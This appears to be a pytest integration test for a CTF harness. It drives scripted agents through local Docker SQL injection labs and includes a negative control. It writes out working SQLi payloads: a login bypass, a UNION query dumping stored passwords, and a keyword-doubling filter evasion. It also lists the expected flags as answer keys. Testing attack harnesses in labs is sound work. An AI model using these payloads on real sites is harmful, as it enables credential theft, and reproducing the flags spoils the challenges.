"""Reviewed Docker SQLi v1 positive and negative acceptance."""

import asyncio
import json
from collections.abc import Mapping
from pathlib import Path
from urllib.parse import quote
from uuid import uuid4

import pytest

from ctf_harness.config import InspectionResult, inspect_configuration
from ctf_harness.contracts.enums import Phase, TerminationReason, Worker
from ctf_harness.contracts.run import RunInputs, RunState, initial_state
from ctf_harness.docker_lab import DockerLabManager
from ctf_harness.graph import GraphRunExecutor
from ctf_harness.ports import ModelResponse, ToolPort
from ctf_harness.regex_matcher import PythonRegexFlagMatcher
from ctf_harness.testing.capture import InMemoryEvidenceStore
from ctf_harness.testing.scripted_model import ScriptedModel
from ctf_harness.transports.http import ScopedHTTPTransport
from ctf_harness.transports.tool import ScopedTool

pytestmark = [pytest.mark.integration, pytest.mark.enable_socket]

ROOT = Path(__file__).resolve().parents[2]


def response(value: object) -> ModelResponse:
    return ModelResponse(content=json.dumps(value), model_id="stub", usage={})


def proposal(
    index: int,
    *,
    template_id: str,
    objective: str,
    inputs: dict[str, str],
) -> ModelResponse:
    return response(
        {
            "kind": "task",
            "reasoning": "CURRENT STATE: the reviewed SQLi fixture is ready.",
            "phase": Phase.EXPLOITATION.value,
            "transition_reason": "reviewed SQLi fixture",
            "objective": objective,
            "task": {
                "worker": Worker.HTTP.value,
                "vulnerability_class": "sqli",
                "template_id": template_id,
                "template_revision": "1",
                "inputs": inputs,
                "evidence_dependencies": [],
            },
        }
    )


def preparation(index: int, tool: Mapping[str, object]) -> ModelResponse:
    return response({"task_id": f"task-{index}", "tool": tool})


def interpretation(index: int) -> ModelResponse:
    return response(
        {
            "task_id": f"task-{index}",
            "assessment": "inconclusive",
            "evidence_basis": "no_change",
            "evidence_ids": [],
            "explanation": "reviewed fixture response",
        }
    )


def manager(
    inspection: InspectionResult,
    deployment_file: Path,
    state: RunState,
) -> DockerLabManager:
    index = next(
        index for index, lab in enumerate(inspection.labs) if lab.lab_id == state.config.lab_id
    )
    lab = inspection.labs[index]
    assert lab.docker is not None
    manifest = (deployment_file.parent / inspection.configuration.lab_manifests[index]).resolve()
    return DockerLabManager(
        configuration=lab.docker,
        compose_file=manifest.parent / lab.docker.compose_file,
        run_id=state.run_id,
    )


def live_tool(state: RunState) -> ScopedTool:
    return ScopedTool(
        ScopedHTTPTransport(
            state.config.target_origin,
            stored_response_bytes=state.config.deployment.limits.stored_response_bytes,
        ),
        browser_action_limit=state.config.deployment.limits.browser_actions_per_call,
    )


def lab1_flow(state: RunState) -> tuple[GraphRunExecutor, ToolPort]:
    payload = quote("admin' -- -", safe="")
    login = {
        "kind": "http",
        "method": "POST",
        "url": state.config.target_origin + "/hms/admin/index.php",
        "headers": {"Content-Type": "application/x-www-form-urlencoded"},
        "body": f"username={payload}&password=password&submit=",
    }
    dashboard = {
        "kind": "http",
        "method": "GET",
        "url": state.config.target_origin + "/hms/admin/dashboard.php",
        "headers": {},
    }
    planner = ScriptedModel(
        [
            proposal(
                1,
                template_id="lab1-admin-login",
                objective="authenticate with reviewed SQLi",
                inputs={"username": "admin' -- -"},
            ),
            proposal(
                2,
                template_id="lab1-dashboard-read",
                objective="read authenticated dashboard",
                inputs={},
            ),
        ]
    )
    worker = ScriptedModel(
        [
            preparation(1, login),
            interpretation(1),
            preparation(2, dashboard),
        ]
    )
    tool = live_tool(state)
    graph = GraphRunExecutor(
        planner=planner,
        http_worker=worker,
        browser_worker=ScriptedModel([]),
        tool=tool,
        evidence_store=InMemoryEvidenceStore(),
        flag_matcher=PythonRegexFlagMatcher(),
        execution_mode="live",
    )
    return graph, tool


def level_flow(
    state: RunState, *, template_id: str, path: str, query: str, task_id: int
) -> tuple[GraphRunExecutor, ToolPort]:
    action = {
        "kind": "http",
        "method": "GET",
        "url": state.config.target_origin + path + "?q=" + quote(query, safe=""),
        "headers": {},
    }
    tool = live_tool(state)
    graph = GraphRunExecutor(
        planner=ScriptedModel(
            [
                proposal(
                    task_id,
                    template_id=template_id,
                    objective="reviewed SQL injection",
                    inputs={"q": query},
                ),
                response(
                    {
                        "kind": "task_exhausted",
                        "reasoning": "The reviewed SQLi fixture run is complete.",
                        "reason": "done",
                    }
                ),
            ]
        ),
        http_worker=ScriptedModel([preparation(task_id, action), interpretation(task_id)]),
        browser_worker=ScriptedModel([]),
        tool=tool,
        evidence_store=InMemoryEvidenceStore(),
        flag_matcher=PythonRegexFlagMatcher(),
        execution_mode="live",
    )
    return graph, tool


@pytest.mark.parametrize(
    ("challenge", "target_url", "expected_flag", "expected_lab_id", "expected_templates"),
    [
        (
            "lab1",
            "http://172.30.1.10/hms/admin/",
            "FAMAF{tHE_aDmIn_AccOunT_shOUld_StAy_sAfE}",
            "sql-lab1-admin",
            (
                "lab1-admin-read",
                "lab1-admin-login",
                "lab1-dashboard-read",
                "lab1-admin-recon",
            ),
        ),
        (
            "lab2",
            "http://172.30.2.10/level1.php",
            "FAMAF{ok_yoU_diD_LeaRn_someThing}",
            "sql-lab2-level1",
            ("lab2-level1", "lab2-level1-recon"),
        ),
        (
            "lab3",
            "http://172.30.2.10/level3.php",
            "FAMAF{tHIs_wAS_NOT_an_EasY_TASk}",
            "sql-lab3-level3",
            ("lab3-level3", "lab3-level3-recon"),
        ),
    ],
)
def test_reviewed_sqli_docker_challenges(
    challenge: str,
    target_url: str,
    expected_flag: str,
    expected_lab_id: str,
    expected_templates: tuple[str, ...],
) -> None:
    deployment_file = ROOT / "config/deployment.live.example.toml"
    inspection = inspect_configuration(deployment_file)
    state = initial_state(
        f"live-{challenge}-{uuid4().hex}",
        RunInputs(
            target_url=target_url,
            max_iterations=20,
            flag_regex=r"FAMAF\{[^}]+\}",
        ),
        inspection,
    )
    assert state.config.lab_id == expected_lab_id
    assert tuple(template.template_id for template in state.config.action_templates) == (
        expected_templates
    )
    docker = manager(inspection, deployment_file, state)

    async def exercise() -> RunState:
        await docker.reset()
        try:
            if challenge == "lab1":
                graph, _ = lab1_flow(state)
            elif challenge == "lab2":
                graph, _ = level_flow(
                    state,
                    template_id="lab2-level1",
                    path="/level1.php",
                    query="' UNION SELECT NULL, username, password FROM unc_accounts -- ",
                    task_id=1,
                )
            else:
                graph, _ = level_flow(
                    state,
                    template_id="lab3-level3",
                    path="/level3.php",
                    query=(
                        "' UNIUNIONON SELSELECTECT NULL, username, password FROM unc_accounts -- "
                    ),
                    task_id=1,
                )
            return await graph.run(state)
        finally:
            await docker.cleanup()

    finished = asyncio.run(exercise())
    assert finished.termination_reason == TerminationReason.FLAG_FOUND, finished.model_dump_json(
        indent=2
    )
    assert finished.flag_matches
    assert finished.flag_matches[0].text == expected_flag
    assert finished.findings
    assert finished.findings[0].status.value == "confirmed"


def test_parameterized_sqli_control_does_not_confirm() -> None:
    deployment_file = ROOT / "config/deployment.negative.example.toml"
    inspection = inspect_configuration(deployment_file)
    state = initial_state(
        f"negative-sqli-{uuid4().hex}",
        RunInputs(
            target_url="http://172.30.3.10/",
            max_iterations=10,
            flag_regex=r"FAMAF\{[^}]+\}",
        ),
        inspection,
    )
    docker = manager(inspection, deployment_file, state)
    graph, _ = level_flow(
        state,
        template_id="negative-level1",
        path="/",
        query="' UNION SELECT NULL, NULL -- ",
        task_id=1,
    )

    async def exercise() -> RunState:
        await docker.reset()
        try:
            return await graph.run(state)
        finally:
            await docker.cleanup()

    finished = asyncio.run(exercise())
    assert finished.termination_reason == TerminationReason.TASK_EXHAUSTED
    assert not finished.flag_matches
    assert not finished.findings
